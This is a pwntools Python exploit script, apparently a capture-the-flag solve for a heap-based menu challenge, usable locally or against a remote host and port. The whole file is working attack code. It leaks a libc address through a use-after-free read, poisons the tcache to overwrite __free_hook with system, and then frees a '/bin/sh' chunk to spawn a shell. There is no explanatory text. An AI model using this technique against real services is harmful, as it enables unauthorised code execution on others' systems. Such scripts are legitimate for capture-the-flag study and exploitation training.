from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    return p64(_data, endian)

chall = conn()

def _send(_rgx, _data):
    chall.sendafter(_rgx, _data)

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _new(_idx, _size, _data):
    _sendline(b'>', b'1')
    _sendline(b'>', str(_idx).encode())
    _sendline(b'>', str(_size).encode())
    _send(b'>', _data)

def _del(_idx):
    _sendline(b'>', b'2')
    _sendline(b'>', str(_idx).encode())

def _edit(_idx, _data):
    _sendline(b'>', b'3')
    _sendline(b'>', str(_idx).encode())
    _send(b'>', _data)

def _view(_idx):
    _sendline(b'>', b'4')
    _sendline(b'>', str(_idx).encode())

def _aaw(_addr, _data, _idx):
    for i in range(_idx, _idx - 3, -1):
        _del(i)
    _edit(_idx - 3, p(_addr) + b'\n')
    check()
    _new(_idx - 3, 0x38, p(0xdeadbeef) + b'\n')
    _new(_idx - 2, 0x38, _data)

def main():
    _new(0, 0x48, b'/bin/sh\x00\n')
    _new(1, 0x440, b'/bin/sh\x00\n')
    for i in range(2, 10):
        _new(i, 0x48, b'/bin/sh\x00\n')
    _del(1)
    _view(1)
    chall.recvuntil(b'\xe0')
    libc.address = int.from_bytes(b'\xe0' + chall.recv(5), 'little') - 0x1ecbe0
    log.info(f"Libc base: {hex(libc.address)}")
    for i in range(8, 5, -1):
        _del(i)
    _edit(6, p(libc.sym['__free_hook']) + b'\n')
    _new(6, 0x48, b'/bin/sh\x00\n')
    _new(7, 0x48, p(libc.sym['system']) + b'\n')
    _del(9)
    check()

if __name__ == "__main__":
    main()
